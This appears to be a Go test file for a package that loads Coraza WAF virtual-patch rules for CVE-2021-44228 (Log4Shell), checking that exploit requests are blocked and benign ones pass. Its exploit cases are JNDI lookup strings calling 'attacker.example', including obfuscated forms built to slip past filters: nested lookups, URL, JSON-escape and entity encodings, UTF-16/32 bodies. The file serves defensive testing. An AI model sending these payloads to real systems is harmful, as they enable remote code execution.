package vpatch

import (
	"encoding/binary"
	"errors"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/corazawaf/coraza/v3"
)

// request is what the engine is shown: a request line, headers and a body.
type request struct {
	name    string
	method  string
	uri     string
	headers map[string]string
	body    string
}

// verdict runs the request phases of a real Coraza engine loaded with
// directives, and returns the status it interrupts with (0 for none) and the
// rule ids that matched.
func verdict(t *testing.T, directives string, r request) (int, []int) {
	t.Helper()
	engine, err := coraza.NewWAF(coraza.NewWAFConfig().WithDirectives(directives))
	if err != nil {
		t.Fatalf("load directives: %v\n%s", err, directives)
	}
	tx := engine.NewTransaction()
	defer func() { _ = tx.Close() }()
	method := r.method
	if method == "" {
		method = "GET"
	}
	tx.ProcessURI(r.uri, method, "HTTP/1.1")
	tx.AddRequestHeader("Host", "app.example.com")
	for k, v := range r.headers {
		tx.AddRequestHeader(k, v)
	}
	status := 0
	if it := tx.ProcessRequestHeaders(); it != nil {
		status = it.Status
	}
	if status == 0 && r.body != "" {
		if it, _, err := tx.WriteRequestBody([]byte(r.body)); err != nil {
			t.Fatalf("body: %v", err)
		} else if it != nil {
			status = it.Status
		}
	}
	if status == 0 {
		it, err := tx.ProcessRequestBody()
		if err != nil {
			t.Fatalf("process body: %v", err)
		}
		if it != nil {
			status = it.Status
		}
	}
	var ids []int
	for _, m := range tx.MatchedRules() {
		if id := m.Rule().ID(); id > rawBodyRuleID && id <= LastRuleID {
			ids = append(ids, id)
		}
	}
	return status, ids
}

// JSONEscape is the JSON escape of one UTF-16 code unit, built with an
// explicit backslash so no tool or literal can decode it first.
func JSONEscape(hex string) string { return string(rune(0x5c)) + "u" + hex }

// encodeUTF re-encodes s as UTF-16 (width 2) or UTF-32 (width 4), little or
// big endian, with a byte order mark when bom is set: a whole body that JSON
// parsers following RFC 4627 detection, and every XML parser, decode alone.
func encodeUTF(s string, width int, bigEndian, bom bool) string {
	var units []uint32
	if bom {
		units = append(units, 0xfeff)
	}
	for _, r := range s {
		if width == 2 {
			for _, u := range utf16.Encode([]rune{r}) {
				units = append(units, uint32(u))
			}
		} else {
			units = append(units, uint32(r))
		}
	}
	var b []byte
	for _, u := range units {
		unit := make([]byte, 4)
		if bigEndian {
			binary.BigEndian.PutUint32(unit, u)
			unit = unit[4-width:]
		} else {
			binary.LittleEndian.PutUint32(unit, u)
			unit = unit[:width]
		}
		b = append(b, unit...)
	}
	return string(b)
}

// multipart builds a multipart/form-data body with one part.
func multipart(disposition, content string) string {
	return strings.ReplaceAll("--XX\nContent-Disposition: form-data; "+disposition+"\nContent-Type: text/plain\n\n"+content+"\n--XX--\n", "\n", "\r\n")
}

var multipartType = map[string]string{"Content-Type": "multipart/form-data; boundary=XX"}

// The catalog's exploit and benign requests, per CVE. blockedOnPurpose are
// requests that are not exploits but that the rule refuses by design; the
// scope text says so.
var catalogCases = map[string]struct {
	exploits         []request
	benign           []request
	blockedOnPurpose []request
}{
	"CVE-2021-44228": {
		exploits: []request{
			{name: "header", uri: "/", headers: map[string]string{"X-Api-Version": "${jndi:ldap://attacker.example/a}"}},
			{name: "user agent", uri: "/", headers: map[string]string{"User-Agent": "${jndi:rmi://attacker.example/a}"}},
			{name: "query", uri: "/search?q=" + url.QueryEscape("${jndi:dns://attacker.example/a}")},
			{name: "upper case", uri: "/", headers: map[string]string{"Referer": "${JNDI:LDAP://attacker.example/a}"}},
			{name: "nested lookups", uri: "/", headers: map[string]string{"X-Forwarded-For": "${${lower:j}${lower:n}di:ldap://attacker.example/a}"}},
			{name: "default-value lookups", uri: "/", headers: map[string]string{"X-Api-Version": "${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.example/a}"}},
			{name: "double url encoding", uri: "/?q=%2524%257Bjndi:ldap://attacker.example/a%257D"},
			{name: "cookie", uri: "/", headers: map[string]string{"Cookie": "session=${jndi:ldap://attacker.example/a}"}},
			{name: "form body", method: "POST", uri: "/login",
				headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				body:    "user=" + url.QueryEscape("${jndi:ldap://attacker.example/a}") + "&pass=x"},
			{name: "json body", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"${jndi:ldap://attacker.example/a}"}`},
			// Escapes the application's parser decodes before Log4j sees the string.
			{name: "json escaped dollar", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"` + JSONEscape("0024") + `{jndi:ldap://attacker.example/a}"}`},
			{name: "json escaped letter", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"${` + JSONEscape("006a") + `ndi:ldap://attacker.example/a}"}`},
			{name: "json escaped brace and colon", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"$` + JSONEscape("007b") + `jndi` + JSONEscape("003a") + `ldap://attacker.example/a}"}`},
			{name: "json escaped upper-case hex", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"${` + JSONEscape("004A") + `NDI:ldap://attacker.example/a}"}`},
			{name: "json escaped entity", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"` + JSONEscape("0026") + `#36;{jndi:ldap://attacker.example/a}"}`},
			{name: "xml decimal entity", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/xml"},
				body:    `<a>&#36;{jndi:ldap://attacker.example/a}</a>`},
			{name: "xml hex entity", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "text/xml"},
				body:    `<a>&#x24;&#x7b;jndi:ldap://attacker.example/a}</a>`},
			{name: "multipart filename", method: "POST", uri: "/upload", headers: multipartType,
				body: multipart(`name="f"; filename="${jndi:ldap://attacker.example/a}"`, "hello")},
			{name: "multipart file content", method: "POST", uri: "/upload", headers: multipartType,
				body: multipart(`name="f"; filename="a.txt"`, "${jndi:ldap://attacker.example/a}")},
			{name: "multipart field", method: "POST", uri: "/upload", headers: multipartType,
				body: multipart(`name="user"`, "${jndi:ldap://attacker.example/a}")},
			{name: "long key before a nested default", uri: "/",
				headers: map[string]string{"X-A": "${" + strings.Repeat("a", 40) + ":-${jndi:ldap://attacker.example/a}}"}},
			{name: "spaces in the lookup", uri: "/", headers: map[string]string{"X-A": "${ jndi : ldap://attacker.example/a}"}},
			{name: "body without a content type", method: "POST", uri: "/api", body: "${jndi:ldap://attacker.example/a}"},
			{name: "upper-case form content type", method: "POST", uri: "/login",
				headers: map[string]string{"Content-Type": "Application/X-WWW-Form-Urlencoded"},
				body:    "user=%24%7Bjndi:ldap://attacker.example/a%7D"},
			{name: "html entities in a header", uri: "/", headers: map[string]string{"X-A": "&#36;&#123;jndi:ldap://attacker.example/a}"}},
		},
		blockedOnPurpose: []request{
			// A lookup nested in another is how the obfuscated forms spell
			// jndi, so any nested ${...${ is refused, as CRS 944150 does.
			{name: "nested template in a header", uri: "/", headers: map[string]string{"X-Template": "${a${b}}"}},
			{name: "nested shell default in a body", method: "POST", uri: "/run",
				headers: map[string]string{"Content-Type": "text/plain"}, body: "echo ${PATH:-${HOME}/bin}"},
		},
		benign: []request{
			{name: "plain get", uri: "/index.html?page=2"},
			{name: "template-looking text", uri: "/?q=" + url.QueryEscape("cost is ${price} in $USD")},
			{name: "word jndi without a lookup", uri: "/docs/jndi-overview"},
			{name: "shell variable", uri: "/", headers: map[string]string{"X-Note": "${HOME}/bin"}},
			{name: "json body", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"Jane","tags":["a","b"]}`},
		},
	},
}

func init() {
	// Whole-body re-encodings (#4118 re-review), as exploit and benign cases.
	c := catalogCases["CVE-2021-44228"]
	exploit := `{"name":"${jndi:ldap://attacker.example/a}"}`
	for _, e := range []struct {
		name, contentType string
		width             int
		bigEndian, bom    bool
	}{
		{"UTF-16LE json, no BOM or charset", "application/json", 2, false, false},
		{"UTF-16BE json with a BOM", "application/json; charset=utf-16", 2, true, true},
		{"UTF-32BE json", "application/json", 4, true, false},
		{"UTF-32LE json with a BOM", "application/json", 4, false, true},
	} {
		c.exploits = append(c.exploits, request{name: e.name, method: "POST", uri: "/api",
			headers: map[string]string{"Content-Type": e.contentType}, body: encodeUTF(exploit, e.width, e.bigEndian, e.bom)})
	}
	c.exploits = append(c.exploits, request{name: "UTF-16 xml", method: "POST", uri: "/api",
		headers: map[string]string{"Content-Type": "application/xml"},
		body:    encodeUTF(`<?xml version="1.0" encoding="UTF-16"?><a>${jndi:ldap://attacker.example/a}</a>`, 2, false, true)})
	c.benign = append(c.benign, request{name: "UTF-16 json with a template", method: "POST", uri: "/api",
		headers: map[string]string{"Content-Type": "application/json; charset=utf-16"},
		body:    encodeUTF(`{"greeting":"hello ${name}, see ${url}"}`, 2, false, true)})
	catalogCases["CVE-2021-44228"] = c
}

// Every catalog entry blocks its exploit requests and passes benign ones, in a
// real Coraza engine.
func TestCatalog_BlocksExploitPassesBenign(t *testing.T) {
	for _, cve := range CVEs() {
		c, ok := catalogCases[cve]
		if !ok {
			t.Errorf("%s has no test cases", cve)
			continue
		}
		directives, err := Directives(true, cve)
		if err != nil {
			t.Fatalf("%s: %v", cve, err)
		}
		for _, r := range c.exploits {
			if status, _ := verdict(t, directives, r); status != 403 {
				t.Errorf("%s exploit %q: status %d, want 403", cve, r.name, status)
			}
		}
		for _, r := range c.benign {
			if status, ids := verdict(t, directives, r); status != 0 || len(ids) != 0 {
				t.Errorf("%s benign %q: status %d, rules %v, want it to pass", cve, r.name, status, ids)
			}
		}
		for _, r := range c.blockedOnPurpose {
			if status, _ := verdict(t, directives, r); status != 403 {
				t.Errorf("%s %q is refused by design: status %d, want 403", cve, r.name, status)
			}
		}
	}
	for cve := range catalogCases {
		if _, err := Lookup(cve); err != nil {
			t.Errorf("test cases for %s, which is not in the catalog", cve)
		}
	}
}

// Detecting records the match and lets the request through.
func TestDirectives_DetectOnly(t *testing.T) {
	directives, err := Directives(false, "CVE-2021-44228")
	if err != nil {
		t.Fatal(err)
	}
	exploit := catalogCases["CVE-2021-44228"].exploits[0]
	status, ids := verdict(t, directives, exploit)
	if status != 0 {
		t.Errorf("detecting interrupted with %d", status)
	}
	if len(ids) == 0 {
		t.Error("detecting recorded no match")
	}
}

// The handler loads nothing but the patch: no CRS, and the marker that tells
// it from a tenant WAF handler comes first.
func TestDirectives_Shape(t *testing.T) {
	d, err := Directives(true, "cve-2021-44228")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(d, Marker+"\n") {
		t.Errorf("directives do not start with the marker:\n%s", d)
	}
	if !IsPatch(d) || IsPatch("SecRuleEngine On") {
		t.Error("IsPatch does not tell patch directives from others")
	}
	for _, forbidden := range []string{"Include", "@owasp_crs", "@crs-setup"} {
		if strings.Contains(d, forbidden) {
			t.Errorf("directives load %q:\n%s", forbidden, d)
		}
	}
	for _, want := range []string{"SecRuleEngine On", "SecRequestBodyAccess On", "SecRequestBodyLimitAction ProcessPartial"} {
		if !strings.Contains(d, want) {
			t.Errorf("directives lack %q:\n%s", want, d)
		}
	}
	again, _ := Directives(true, "CVE-2021-44228", "CVE-2021-44228")
	if again != d {
		t.Error("the same patches give different directives")
	}
	if _, err := Directives(true); err == nil {
		t.Error("directives with no CVE")
	}
}

var ruleID = regexp.MustCompile(`id:(\d+)`)

// Rule ids are unique across the catalog and inside the reserved range.
func TestCatalog_RuleIDs(t *testing.T) {
	seen := map[int]string{}
	for _, cve := range CVEs() {
		e, err := Lookup(cve)
		if err != nil {
			t.Fatal(err)
		}
		matches := ruleID.FindAllStringSubmatch(e.Rules, -1)
		if len(matches) == 0 {
			t.Errorf("%s has no rule ids", cve)
		}
		for _, m := range matches {
			id, _ := strconv.Atoi(m[1])
			if id < FirstRuleID || id > LastRuleID {
				t.Errorf("%s: rule id %d outside %d-%d", cve, id, FirstRuleID, LastRuleID)
			}
			if other, dup := seen[id]; dup {
				t.Errorf("rule id %d in %s and %s", id, other, cve)
			}
			seen[id] = cve
		}
	}
}

func TestLookup_Unknown(t *testing.T) {
	for _, cve := range []string{"CVE-1999-0001", "", "not a cve"} {
		if _, err := Lookup(cve); !errors.Is(err, ErrNoPatch) {
			t.Errorf("Lookup(%q) = %v, want ErrNoPatch", cve, err)
		}
		if _, err := Directives(true, cve); !errors.Is(err, ErrNoPatch) {
			t.Errorf("Directives(%q) = %v, want ErrNoPatch", cve, err)
		}
	}
	if e, err := Lookup(" cve-2021-44228 "); err != nil || e.CVE != "CVE-2021-44228" {
		t.Errorf("Lookup normalizes the id: %+v, %v", e, err)
	}
}
